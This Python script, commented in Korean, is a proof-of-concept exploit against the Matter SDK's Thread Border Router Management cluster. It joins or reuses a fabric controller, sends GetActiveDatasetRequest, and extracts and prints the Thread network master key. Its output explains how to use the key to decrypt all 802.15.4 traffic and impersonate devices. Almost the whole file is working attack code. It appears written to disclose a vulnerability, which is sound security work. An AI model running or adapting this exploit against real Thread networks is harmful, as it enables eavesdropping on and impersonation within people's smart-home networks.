#!/usr/bin/env python3
"""
PoC: Thread Network Master Key Extraction via Matter TBR Cluster

취약점:
    GetActiveDatasetRequest 커맨드가 CASE 세션(=Fabric 구성원 인증)만 확인하고
    Thread Network Master Key를 포함한 Active Dataset 전체를 반환한다.

근거 코드:
    src/app/clusters/thread-border-router-management-server/
    thread-border-router-management-server.cpp:64-78

    Status HandleGetDatasetRequest(...) {
        VerifyOrReturnValue(IsCommandOverCASESession(ctx), Status::UnsupportedAccess);
        //  ↑ CASE 세션 여부만 확인. Fabric Admin 권한 추가 검사 없음.
        CHIP_ERROR err = mDelegate->GetDataset(dataset, type);
        // dataset에 MasterKey TLV(type=5)가 포함된 채로 반환
        ...
    }

공격 영향:
    - Fabric에 속한 Matter 컨트롤러(또는 탈취된 Matter 기기) 하나만으로
      Thread 네트워크 암호화 키(128-bit AES) 탈취 가능
    - 탈취한 키로 Thread 네트워크 전체 802.15.4 트래픽 복호화
    - Thread 네트워크 내 임의 기기로 사칭(네트워크 키 재사용)

사전 조건:
    - TBR(Thread Border Router) 기기가 Matter Fabric에 커미셔닝 되어 있을 것
    - 공격자가 동일 Fabric에 컨트롤러 하나를 추가할 수 있을 것
      (정상 커미셔닝 절차 또는 탈취된 컨트롤러 사용)

사용법:
    # SDK 빌드 후 venv 활성화 필요:
    # ./scripts/build_python.sh --install_virtual_env out/venv
    # source out/venv/bin/activate

    # 신규 커미셔닝 후 탈취:
    python3 poc_thread_key_extract.py \\
        --setup-code MT:XXXXXX --node-id 1 --endpoint 1

    # 이미 커미셔닝된 기기에서 직접 탈취:
    python3 poc_thread_key_extract.py \\
        --already-commissioned --node-id 1 --endpoint 1

    # SDK 없이 Dataset 파싱만 (캡처된 트래픽 분석):
    python3 poc_thread_key_extract.py \\
        --parse-only 0E08000000000001000000030000...
"""

import argparse
import asyncio
import logging
import struct
import sys
import os

logging.basicConfig(level=logging.WARNING)
logger = logging.getLogger("poc")

# ── Thread Dataset TLV 타입 (Thread Specification 기준) ───────────────────────
THREAD_TLV_TYPES = {
    0:  "Channel",
    1:  "PAN ID",
    2:  "Extended PAN ID",
    3:  "Network Name",
    4:  "PSKc (Commissioner Credential)",
    5:  "Network Master Key",        # ← 공격 목표
    7:  "Mesh Local Prefix",
    12: "Security Policy",
    14: "Active Timestamp",
    52: "Delay Timer",
    53: "Channel Mask",
}


def parse_thread_dataset_tlv(raw: bytes) -> dict:
    """Thread Operational Dataset TLV 파싱 (base format only, per spec)."""
    result = {}
    idx = 0
    while idx < len(raw):
        if idx + 2 > len(raw):
            break
        tlv_type   = raw[idx]
        tlv_length = raw[idx + 1]
        idx += 2

        # 0xFF는 extended format escape — datasets에서는 허용되지 않음
        if tlv_length == 0xFF:
            logger.warning(f"확장 TLV 포맷 발견 (type={tlv_type}) — 비정상 데이터")
            if idx + 2 > len(raw):
                break
            tlv_length = struct.unpack_from(">H", raw, idx)[0]
            idx += 2

        if idx + tlv_length > len(raw):
            logger.warning(f"TLV 길이 초과 (type={tlv_type}, len={tlv_length})")
            break

        tlv_value = raw[idx:idx + tlv_length]
        idx += tlv_length

        name = THREAD_TLV_TYPES.get(tlv_type, f"Unknown(type=0x{tlv_type:02X})")
        result[name] = (tlv_type, tlv_value)

    return result


def display_dataset(parsed: dict, raw: bytes):
    print("\n" + "═" * 64)
    print("  Thread Active Dataset — 파싱 결과")
    print("═" * 64)

    master_key = None
    for name, (tlv_type, value) in parsed.items():
        hex_val = value.hex().upper()

        # 가독성 변환
        if tlv_type == 3:   # Network Name
            try:
                extra = f'  ("{value.decode("utf-8")}")'
            except Exception:
                extra = ""
        elif tlv_type == 1 and len(value) == 2:
            extra = f"  (0x{struct.unpack('>H', value)[0]:04X})"
        elif tlv_type == 0 and len(value) == 3:
            ch = struct.unpack('>H', value[1:])[0]
            extra = f"  (Channel {ch}, Page {value[0]})"
        elif tlv_type == 14 and len(value) == 8:
            ts = struct.unpack('>Q', value)[0] >> 16
            extra = f"  (Sequence {ts})"
        else:
            extra = ""

        if tlv_type == 5:  # Master Key
            print(f"\n  ┌─ {name} ← 공격 목표")
            print(f"  │  {hex_val}{extra}")
            print(f"  └─ {'─' * (len(hex_val) + len(extra))}")
            master_key = value
        else:
            print(f"  {name}: {hex_val}{extra}")

    print("═" * 64)
    print(f"\n  원시 Dataset ({len(raw)} bytes):")
    print(f"  {raw.hex().upper()}")
    print()

    if master_key:
        print("┌─────────────────────────────────────────────────────────────┐")
        print("│               [!!!] ATTACK SUCCEEDED                        │")
        print("├─────────────────────────────────────────────────────────────┤")
        print(f"│  Thread Master Key: {master_key.hex().upper():<38} │")
        print("│                                                              │")
        print("│  활용 방법:                                                  │")
        print("│  1. Wireshark → Edit > Preferences → IEEE 802.15.4          │")
        print("│     → Decryption Keys 에 위 키 입력                          │")
        print("│  2. Thread 네트워크 전체 트래픽 복호화 가능                   │")
        print("│  3. 네트워크 내 임의 기기로 사칭 가능                         │")
        print("└─────────────────────────────────────────────────────────────┘")
        return master_key
    else:
        print("[!] Master Key TLV 없음 — TBR에 Active Dataset이 설정되지 않았거나")
        print("    빈 데이터셋이 반환되었습니다.")
        return None


def poc_parse_only(hex_data: str):
    """SDK 없이 주어진 Dataset hex를 파싱."""
    print("\n[*] Offline 파싱 모드 — SDK 불필요")
    try:
        raw = bytes.fromhex(hex_data.strip().replace(" ", "").replace(":", ""))
    except ValueError as e:
        print(f"[-] 잘못된 hex 데이터: {e}")
        sys.exit(1)

    parsed = parse_thread_dataset_tlv(raw)
    display_dataset(parsed, raw)


async def run_poc(args):
    # Matter Python SDK import
    sdk_candidates = [
        os.path.join(os.path.dirname(os.path.dirname(os.path.abspath(__file__))),
                     "src/controller/python"),
        "/usr/local/lib/python3/dist-packages",
    ]
    for path in sdk_candidates:
        if os.path.isdir(path):
            sys.path.insert(0, path)

    try:
        from matter.ChipStack import ChipStack
        from matter.FabricAdmin import FabricAdmin
        import matter.clusters as Clusters
        from matter import ChipDeviceCtrl
    except ImportError as e:
        print(f"[-] Matter Python SDK import 실패: {e}")
        print()
        print("    SDK 빌드 방법:")
        print("    $ ./scripts/build_python.sh --install_virtual_env out/venv")
        print("    $ source out/venv/bin/activate")
        print()
        print("    SDK 없이 Dataset hex만 파싱하려면:")
        print("    $ python3 poc_thread_key_extract.py --parse-only <hex>")
        sys.exit(1)

    storage_path = "/tmp/poc_matter_storage"
    os.makedirs(storage_path, exist_ok=True)

    print("[*] Matter ChipStack 초기화 중...")
    with ChipStack(persistentStoragePath=f"{storage_path}/storage.json") as stack:
        fabric_admin = FabricAdmin(vendorId=0xFFF1)
        controller   = fabric_admin.NewController()
        node_id      = args.node_id
        endpoint     = args.endpoint

        # ── Step 1: 커미셔닝 ────────────────────────────────────────────────
        if not args.already_commissioned:
            print(f"[*] 커미셔닝 시작 (setup_code={args.setup_code}, node_id={node_id})")
            print( "    → 공격자 컨트롤러를 대상 Fabric에 추가하는 단계")
            try:
                await controller.CommissionWithCode(args.setup_code, node_id)
                print(f"[+] 커미셔닝 완료 — CASE 세션 수립 가능")
            except Exception as e:
                print(f"[-] 커미셔닝 실패: {e}")
                return
        else:
            print(f"[*] 기존 커미셔닝된 노드 사용 (node_id={node_id})")

        # ── Step 2: CASE 세션으로 GetActiveDatasetRequest 전송 ──────────────
        print()
        print(f"[*] 공격 커맨드 전송:")
        print(f"    Node ID  : {node_id} (0x{node_id:016X})")
        print(f"    Endpoint : {endpoint}")
        print(f"    Cluster  : ThreadBorderRouterManagement (0x0452)")
        print(f"    Command  : GetActiveDatasetRequest (0x0000)")
        print()

        try:
            cmd = Clusters.ThreadBorderRouterManagement.Commands.GetActiveDatasetRequest()
            response = await controller.SendCommand(
                nodeId=node_id,
                endpoint=endpoint,
                payload=cmd,
            )
        except Exception as e:
            print(f"[-] 커맨드 전송 실패: {e}")
            print()
            print("    확인 사항:")
            print(f"    - TBR 클러스터가 endpoint {endpoint}에 있는지 확인")
            print( "    - thread-br-app 기본값: endpoint 1")
            print( "    - Descriptor 클러스터로 endpoint 탐색 가능:")
            print(f"    - endpoint 0의 PartsList 속성 조회")
            return

        # ── Step 3: DatasetResponse → Thread Master Key 파싱 ────────────────
        raw = bytes(response.dataset)
        print(f"[+] DatasetResponse 수신 ({len(raw)} bytes)")

        if not raw:
            print("[!] 빈 데이터셋 — TBR에 Active Dataset 미설정")
            print("    SetActiveDatasetRequest로 Dataset 설정 후 재시도")
            return

        parsed = parse_thread_dataset_tlv(raw)
        display_dataset(parsed, raw)


def main():
    parser = argparse.ArgumentParser(
        description="PoC: Thread Network Master Key Extraction via Matter TBR Cluster",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog=__doc__
    )

    mode = parser.add_mutually_exclusive_group(required=True)
    mode.add_argument("--setup-code",
                      help="Matter setup code (QR or manual). 예: MT:XXXXXX")
    mode.add_argument("--already-commissioned", action="store_true",
                      help="이미 커미셔닝된 기기에서 직접 탈취")
    mode.add_argument("--parse-only", metavar="HEX",
                      help="SDK 없이 Dataset hex 파싱만 수행")

    parser.add_argument("--node-id",  type=lambda x: int(x, 0), default=1,
                        help="대상 Node ID (기본값: 1)")
    parser.add_argument("--endpoint", type=int, default=1,
                        help="TBR 클러스터 엔드포인트 (thread-br-app 기본값: 1)")

    args = parser.parse_args()

    print("""
╔══════════════════════════════════════════════════════════════════╗
║  PoC: Thread Network Master Key Extraction via Matter TBR        ║
║  대상: connectedhomeip (Matter SDK)                              ║
║  파일: thread-border-router-management-server.cpp:64             ║
╚══════════════════════════════════════════════════════════════════╝
""")

    if args.parse_only:
        poc_parse_only(args.parse_only)
    else:
        asyncio.run(run_poc(args))


if __name__ == "__main__":
    main()
